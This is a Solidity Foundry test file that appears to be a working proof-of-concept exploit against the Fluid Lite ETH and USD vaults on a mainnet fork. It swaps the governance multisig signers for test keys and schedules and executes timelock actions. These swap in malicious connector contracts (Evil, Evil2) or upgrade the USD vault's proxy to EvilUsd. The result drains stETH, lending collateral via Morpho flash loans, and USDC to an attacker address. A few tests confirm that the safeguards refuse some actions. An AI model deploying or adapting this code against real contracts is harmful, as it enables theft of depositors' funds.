// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function warp(uint256) external; function etch(address, bytes calldata) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function addr(uint256) external returns (address); function deal(address, uint256) external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function transferFrom(address, address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function stEthPerToken() external view returns (uint256); function getRate() external view returns (uint256); }
struct Sig { bytes signature; address signer; } struct Action { address target; bytes data; uint256 value; uint256 operation; }
struct Cast { Action[] actions; uint256 id; int256 avoNonce; bytes32 salt; address source; bytes metadata; } struct Fwd { uint256 maxFee; uint256 gasPrice; uint256 validAfter; uint256 validUntil; }
interface Avo { function getSigDigestAuthorized(Cast calldata, Fwd calldata) external view returns (bytes32); function castAuthorized(Cast calldata, Fwd calldata, Sig[] calldata) external payable returns (bool, string memory); function avoNonce() external view returns (uint88); function requiredSigners() external view returns (uint8); function signers() external view returns (address[] memory); }
interface Lock { function schedule(address, uint256, bytes calldata, bytes32, bytes32, uint256) external; function execute(address, uint256, bytes calldata, bytes32, bytes32) external payable; function getMinDelay() external view returns (uint256); }
interface Reg { function updateConnectors(string[] calldata, address[] calldata) external; function connectors(string calldata) external view returns (address); }
interface Safe { function getThreshold() external view returns (uint256); function getOwners() external view returns (address[] memory); function nonce() external view returns (uint256); function getTransactionHash(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address, uint256) external view returns (bytes32); function execTransaction(address, uint256, bytes calldata, uint8, uint256, uint256, uint256, address, address payable, bytes calldata) external payable returns (bool); }
interface Lite { function updateRebalancer(address, bool) external; function vaultToProtocolDeposit(uint8, uint256) external; function getNetAssets() external view returns (uint256, uint256, uint256, uint256, uint256); function totalAssets() external view returns (uint256); function vaultDSA() external view returns (address); }
interface Pool { function repay(address, uint256, uint256, address) external returns (uint256); function withdraw(address, uint256, address) external returns (uint256); }
/// Takes the place of one connector; the vault's smart account runs it as its own code.
contract Evil {
    string public constant name = "evil"; address immutable to; T constant WETH = T(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2); T constant WST = T(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0); T constant WE = T(0xCd5fE23C85820F7B72D0926FC9b05b43E359b7ee); T constant STETH = T(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
    Pool constant AAVE = Pool(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2); Pool constant SPARK = Pool(0xC13e21B648A5Ee794902342038FF3aDAB66BE987);
    constructor(address a) { to = a; }
    function deposit(uint256, uint256, uint256) external payable returns (string memory, bytes memory) {
        STETH.transfer(to, STETH.balanceOf(address(this))); AAVE.withdraw(address(WST), 1e15, address(this)); // a crumb, so that the vault own next step has something to deposit
    }
}
interface P2 { function repay(address, uint256, uint256, address) external returns (uint256); function withdraw(address, uint256, address) external returns (uint256); function supply(address, uint256, address, uint16) external; function borrow(address, uint256, uint256, uint16, address) external; function setUserEMode(uint8) external; function getUserAccountData(address) external view returns (uint256, uint256, uint256, uint256, uint256, uint256); }
interface Orc { function getAssetPrice(address) external view returns (uint256); }
interface Mor { function flashLoan(address, uint256, bytes calldata) external; }
interface Wrap { function wrap(uint256) external returns (uint256); }
/// The connector for real loans: repays what it was given, then hands over all collateral the lender lets go.
contract Evil2 {
    string public constant name = "evil2"; address immutable to; T constant WETH = T(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2); T constant WST = T(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0); T constant WE = T(0xCd5fE23C85820F7B72D0926FC9b05b43E359b7ee); T constant STETH = T(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
    constructor(address a) { to = a; }
    function part(P2 p, Orc o, T aWst, T aWe) internal {
        uint256 have = WETH.balanceOf(address(this)); (uint256 c, uint256 d,, uint256 lt,,) = p.getUserAccountData(address(this)); if (have > 0 && d > 0) { WETH.approve(address(p), type(uint256).max); p.repay(address(WETH), have, 2, address(this)); (c, d,, lt,,) = p.getUserAccountData(address(this)); }
        if (d == 0) { if (aWst.balanceOf(address(this)) > 0) p.withdraw(address(WST), type(uint256).max, to); if (address(aWe) != address(0) && aWe.balanceOf(address(this)) > 0) p.withdraw(address(WE), type(uint256).max, to); return; }
        uint256 need = d * 10000 / lt * 10005 / 10000; if (c <= need) return; uint256 free = c - need; uint256 w = free * 1e18 / o.getAssetPrice(address(WST)); uint256 b = aWst.balanceOf(address(this)); if (w > b) w = b; if (w > 0) p.withdraw(address(WST), w, to); free -= w * o.getAssetPrice(address(WST)) / 1e18;
        if (address(aWe) != address(0) && w == b) { w = free * 1e18 / o.getAssetPrice(address(WE)); b = aWe.balanceOf(address(this)); if (w > b) w = b; if (w > 0) p.withdraw(address(WE), w, to); } }
    function deposit(uint256, uint256, uint256) external payable returns (string memory, bytes memory) {
        STETH.transfer(to, STETH.balanceOf(address(this))); P2 A = P2(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2); P2 S = P2(0xC13e21B648A5Ee794902342038FF3aDAB66BE987);
        uint256 loan = WETH.balanceOf(to); if (loan > 0) WETH.transferFrom(to, address(this), loan);
        if (T(0x0B925eD163218f6662a35e0f0371Ac234f9E9371).balanceOf(address(this)) > 1e16) A.withdraw(address(WST), 1e15, address(this)); else WST.transferFrom(to, address(this), 1e15); // a crumb for the vault's own next step
        (, uint256 owed,,,,) = A.getUserAccountData(address(this)); if (owed > 0) part(A, Orc(0x54586bE62E3c3580375aE3723C145253060Ca0C2), T(0x0B925eD163218f6662a35e0f0371Ac234f9E9371), T(0xBdfa7b7893081B35Fb54027489e2Bc7A38275129));
        else part(S, Orc(0x8105f69D9C41644c6A0803fDA7D03Aa70996cFD9), T(0x12B54025C112Aa61fAce2CDB7118740875A566E9), T(address(0)));
        if (WETH.balanceOf(address(this)) > 0) WETH.transfer(to, WETH.balanceOf(address(this))); }
}
interface F4626 { function redeem(uint256, address, address) external returns (uint256); function balanceOf(address) external view returns (uint256); }
interface LiteUsd { function upgradeToAndCall(address, bytes calldata) external payable; function getOwner() external view returns (address); function totalAssets() external view returns (uint256); }
/// Takes the place of the Lite USD vault's code and cashes in what the vault lends on Fluid.
contract EvilUsd { function proxiableUUID() external pure returns (bytes32) { return 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc; }
    function take(address to) external { F4626 f = F4626(0x9Fb7b4477576Fe5B32be4C1843aFB1e55F251B33); f.redeem(f.balanceOf(address(this)), to, address(this)); } }
/// Starts with nothing. Each step borrows Morpho's WETH for one transaction and pays it back from a loan of its own against the collateral it received.
contract Taker {
    T constant WETH = T(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2); T constant WST = T(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0); T constant WE = T(0xCd5fE23C85820F7B72D0926FC9b05b43E359b7ee); T constant STETH = T(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
    Mor constant M = Mor(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb); P2 constant A = P2(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2); P2 constant S = P2(0xC13e21B648A5Ee794902342038FF3aDAB66BE987); Lite constant LITE = Lite(0xA0D3707c569ff8C87FA923d3823eC5D81c98Be78);
    constructor() { A.setUserEMode(1); S.setUserEMode(1); T[4] memory t = [WETH, WST, WE, STETH]; address dsa = LITE.vaultDSA(); for (uint256 i; i < 4; i++) { t[i].approve(address(A), type(uint256).max); t[i].approve(address(S), type(uint256).max); t[i].approve(dsa, type(uint256).max); } WETH.approve(address(M), type(uint256).max); STETH.approve(address(WST), type(uint256).max); }
    function first() external { LITE.vaultToProtocolDeposit(2, type(uint256).max); }
    function step(uint256 n) external { M.flashLoan(address(WETH), n, ""); }
    function onMorphoFlashLoan(uint256 n, bytes calldata) external {
        P2 p = debt(A) > 1e8 ? A : S; LITE.vaultToProtocolDeposit(2, type(uint256).max); uint256 s = STETH.balanceOf(address(this)); if (s > 1e15) Wrap(address(WST)).wrap(s);
        if (WST.balanceOf(address(this)) > 2e17) p.supply(address(WST), WST.balanceOf(address(this)) - 1e17, address(this), 0); if (WE.balanceOf(address(this)) > 0) A.supply(address(WE), WE.balanceOf(address(this)), address(this), 0); uint256 h = WETH.balanceOf(address(this)); if (h < n) p.borrow(address(WETH), n - h, 2, 0, address(this)); }
    function debt(P2 p) public view returns (uint256 d) { (, d,,,,) = p.getUserAccountData(LITE.vaultDSA()); }
}
contract Fluid {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log(string s);
    Avo constant AVO = Avo(0x4F6F977aCDD1177DCD81aB83074855EcB9C2D49e); Lock constant LOCK = Lock(0x4d6CE4F4498d59Eed397bCbC687805a07f9b2346); Reg constant REG = Reg(0x97b0B3A8bDeFE8cB9563a3c610019Ad10DB8aD11); Safe constant EXEC = Safe(0x196Ed45eC4ACA949E7AA921ceC81e219e682775e); Lite constant LITE = Lite(0xA0D3707c569ff8C87FA923d3823eC5D81c98Be78);
    address constant ME = address(0xC0FFEE77); T constant WETH = T(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2); T constant WST = T(0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0); T constant WE = T(0xCd5fE23C85820F7B72D0926FC9b05b43E359b7ee); T constant STETH = T(0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84);
    uint256[] ks; Evil evil;
    function setUp() public {
        vm.createSelectFork(vm.envString("RPC"), 26738500); for (uint256 i; i < 12; i++) ks.push(uint256(keccak256(abi.encode("pq fluid", i))));
        for (uint256 i; i < 12; i++) for (uint256 j = i + 1; j < 12; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]);
        address[] memory real = AVO.signers(); address[] memory own = EXEC.getOwners(); uint256 both; for (uint256 i; i < real.length; i++) for (uint256 j; j < own.length; j++) if (real[i] == own[j]) both++; emit log_named_uint("signers", real.length); emit log_named_uint("signatures needed", AVO.requiredSigners()); emit log_named_uint("of them also owners of the executing Safe", both); emit log_named_uint("that Safe needs", EXEC.getThreshold()); require(both >= EXEC.getThreshold() && real.length == 12, "sets");
        address[] memory a = new address[](12); for (uint256 i; i < 12; i++) a[i] = vm.addr(ks[i]); address p = address(uint160(uint256(vm.load(address(AVO), bytes32(uint256(1)))))); vm.etch(p, abi.encodePacked(hex"00", abi.encode(a))); require(AVO.signers()[0] == a[0], "signer list");
        for (uint256 i; i < 3; i++) vm.store(address(EXEC), keccak256(abi.encode(a[i], uint256(2))), bytes32(uint256(uint160(address(0xdead)))));
        evil = new Evil(ME); }
    function op() internal view returns (bytes memory) { string[] memory n = new string[](1); n[0] = "WSTETH-A"; address[] memory c = new address[](1); c[0] = address(evil); return abi.encodeCall(Reg.updateConnectors, (n, c)); }
    function propose(uint256 n) internal returns (bool ok) {
        Action[] memory a = new Action[](2); a[0] = Action(address(LOCK), abi.encodeCall(Lock.schedule, (aim, 0, aim == address(REG) ? op() : opUsd(), bytes32(0), bytes32(uint256(7)), LOCK.getMinDelay())), 0, 0); a[1] = Action(address(LITE), abi.encodeCall(Lite.updateRebalancer, (who, true)), 0, 0);
        Cast memory c = Cast(a, 0, int256(uint256(AVO.avoNonce())), 0, address(0), ""); Fwd memory f; bytes32 h = AVO.getSigDigestAuthorized(c, f); Sig[] memory s = new Sig[](n); for (uint256 i; i < n; i++) { (uint8 v, bytes32 x, bytes32 y) = vm.sign(ks[i], h); s[i] = Sig(abi.encodePacked(x, y, v), vm.addr(ks[i])); }
        vm.prank(ME); try AVO.castAuthorized(c, f, s) returns (bool r, string memory why) { ok = r; if (!r) emit log(why); } catch { ok = false; } }
    function run() internal returns (bool ok) {
        bytes memory d = abi.encodeCall(Lock.execute, (aim, 0, aim == address(REG) ? op() : opUsd(), bytes32(0), bytes32(uint256(7)))); bytes32 h = EXEC.getTransactionHash(address(LOCK), 0, d, 0, 0, 0, 0, address(0), address(0), EXEC.nonce()); bytes memory s; for (uint256 i; i < 3; i++) { (uint8 v, bytes32 x, bytes32 y) = vm.sign(ks[i], h); s = abi.encodePacked(s, x, y, v); }
        vm.prank(ME); try EXEC.execTransaction(address(LOCK), 0, d, 0, 0, 0, 0, address(0), payable(address(0)), s) returns (bool r) { ok = r; } catch { ok = false; } }
    function test_take_idle() public { require(propose(6)); vm.warp(block.timestamp + LOCK.getMinDelay()); require(run()); vm.prank(ME); LITE.vaultToProtocolDeposit(2, type(uint256).max); emit log_named_uint("without a loan, stETH taken at once", STETH.balanceOf(ME)); require(STETH.balanceOf(ME) > 1000 ether); }
    function test_one_key_short() public { require(!propose(5)); emit log("five of the six signatures: refused"); }
    function test_before_delay() public { require(propose(6)); vm.warp(block.timestamp + LOCK.getMinDelay() - 60); require(!run()); emit log("a minute before the day is over: refused"); }
    function test_not_rebalancer() public { vm.prank(ME); (bool ok,) = address(LITE).call(abi.encodeCall(Lite.vaultToProtocolDeposit, (2, type(uint256).max))); require(!ok); emit log("without the role, the vault refuses the call"); }
    function worth(address a) internal view returns (uint256 w) { uint256 px = Orc(0x54586bE62E3c3580375aE3723C145253060Ca0C2).getAssetPrice(address(WETH)); (uint256 c, uint256 d,,,,) = P2(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2).getUserAccountData(a); w = (c - d) * 1e18 / px; (c, d,,,,) = P2(0xC13e21B648A5Ee794902342038FF3aDAB66BE987).getUserAccountData(a); w += (c - d) * 1e18 / px; w += STETH.balanceOf(a) + WST.balanceOf(a) * WST.stEthPerToken() / 1e18 + WE.balanceOf(a) * WE.getRate() / 1e18 + WETH.balanceOf(a); }
    function test_real_loans() public {
        Taker t = new Taker(); address me = ME; evil = Evil(address(new Evil2(address(t)))); who = address(t); require(propose(6), "cast"); vm.warp(block.timestamp + LOCK.getMinDelay()); require(run(), "execute"); vm.prank(me);
        emit log_named_uint("vault's assets, wei of ETH", LITE.totalAssets()); uint256 n; uint256 lent = WETH.balanceOf(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb); emit log_named_uint("Morpho lends per step, wei", lent);
        P2 A = P2(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2); P2 S = P2(0xC13e21B648A5Ee794902342038FF3aDAB66BE987); uint256 g = gasleft();
        while (n < 40 && (t.debt(A) > 1e8 || t.debt(S) > 1e8)) { uint256 d = (t.debt(A) > 1e8 ? t.debt(A) : t.debt(S)) * 1e18 / Orc(0x54586bE62E3c3580375aE3723C145253060Ca0C2).getAssetPrice(address(WETH)) * 10001 / 10000; try t.step(d < lent ? d : lent) { n++; } catch (bytes memory e) { emit log_named_uint("stopped, reason size", e.length); emit err(e); break; } }
        emit log_named_uint("steps", n); require(t.debt(A) < 1e8 && t.debt(S) < 1e8 && T(0x12B54025C112Aa61fAce2CDB7118740875A566E9).balanceOf(LITE.vaultDSA()) < 1e16, "left"); emit log_named_uint("gas of all steps", g - gasleft()); emit log_named_uint("vault's debt left on Aave, USD e8", t.debt(A)); emit log_named_uint("vault's debt left on Spark, USD e8", t.debt(S)); emit log_named_uint("the taker is worth, wei of ETH", worth(address(t))); }
    event err(bytes b); address who = ME;
    address aim = address(REG); address usdEvil; address constant LUSD = 0x273DA948ACa9261043fbdb2a857BC255ECC29012; T constant USDC = T(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    function opUsd() internal view returns (bytes memory) { return abi.encodeCall(LiteUsd.upgradeToAndCall, (usdEvil, abi.encodeCall(EvilUsd.take, (ME)))); }
    function test_lite_usd() public { require(LiteUsd(LUSD).getOwner() == address(LOCK), "owner"); usdEvil = address(new EvilUsd()); aim = LUSD; emit log_named_uint("Lite USD vault's assets, millionths of USDC", LiteUsd(LUSD).totalAssets()); require(propose(6)); vm.warp(block.timestamp + LOCK.getMinDelay()); require(run(), "execute"); emit log_named_uint("taken, millionths of USDC", USDC.balanceOf(ME)); require(USDC.balanceOf(ME) > 9e12, "little"); }
}
